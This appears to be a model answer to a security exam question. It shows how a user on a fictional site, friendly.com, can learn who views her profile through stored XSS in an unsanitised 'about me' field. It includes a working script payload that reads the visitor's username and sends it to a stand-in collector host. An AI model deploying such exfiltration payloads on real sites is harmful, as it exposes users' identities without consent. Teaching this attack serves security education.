# Answer A – Privacy Violation (2 points)

**Goal:** Explain how Eve can discover the usernames of the users who view her *friendly.com* profile, despite the platform’s claim that a user cannot know who visited his profile.

---

### 1️⃣ Observation of the vulnerability

* The *about‑me* field is rendered **without sanitisation** – HTML (and consequently JavaScript) that Eve writes is executed in the **context of the visiting user’s browser**.
* When a user logs in, his/her username is displayed on the page (e.g. in a corner banner).  The username is therefore present in the DOM of every page that the logged‑in user visits, including Eve’s profile page.
* The logout URL (`friendly.com/logout`) does **not** provide any protection against script execution; it is just a normal link.

Because the malicious HTML runs with the same origin (`friendly.com`), the script can **read any element** of the page that belongs to the same origin, including the element that shows the current user’s username.

---

### 2️⃣ Exploitation strategy (classic XSS data‑exfiltration)

1. **Inject a script** into the *about‑me* section.
2. When a logged‑in victim loads Eve’s profile, the script executes in the victim’s browser.
3. The script **queries the DOM** to obtain the displayed username (e.g. `document.querySelector('.user‑name')` or any other selector that points to the corner banner).
4. The script **sends the captured username to Eve’s server**.  The simplest way is to create a new `Image` object (or use `fetch`) whose `src` points to an attacker‑controlled URL that contains the username as a query‑string parameter.  Because the request is a **GET** to a different domain, the browser will automatically perform it; no CORS‑preflight is required.

---

### 3️⃣ Concrete payload example

```html
<!-- Eve’s malicious "about me" content -->
<script>
  // 1. Locate the element that contains the logged‑in user’s name.
  //    The exact selector depends on the site’s markup; assume it has the class "username".
  const nameEl = document.querySelector('.username');
  if (nameEl) {
    const username = encodeURIComponent(nameEl.textContent.trim());
    // 2. Exfiltrate the username to Eve’s collector server.
    //    Using an Image ensures the request is sent without needing XHR/fetch.
    const img = new Image();
    img.src = 'https://eve-collector.example.com/collect?user=' + username;
  }
</script>
```

*When a victim visits Eve’s profile:* the script extracts the visible username and forces the browser to make a request to `https://eve-collector.example.com/collect?user=VictimName`.  Eve’s server logs the request and learns the victim’s username.

---

### 4️⃣ Why this works despite the “cannot know who visited” claim

* The claim is only true **if the server does not leak any information** to the client.  By allowing arbitrary HTML in the *about‑me* field, the server unintentionally gives the attacker the ability to **run client‑side code** in the victim’s browser.
* The client‑side code can read any data that the page itself can read (the displayed username) and **send it back** to an attacker‑controlled endpoint.  Therefore the privacy guarantee is broken at the client side, not at the server side.

---

### 5️⃣ Summary of steps Eve must perform
1. Place the JavaScript payload (as shown above) in her *about‑me* profile.
2. Host a server (e.g., `eve-collector.example.com`) that records incoming GET requests.
3. Wait for logged‑in users to view her profile; each request to the collector reveals the visitor’s username.

---

**Result:** Eve can enumerate the usernames of every logged‑in user who visits her profile, violating the intended privacy property of *friendly.com*.
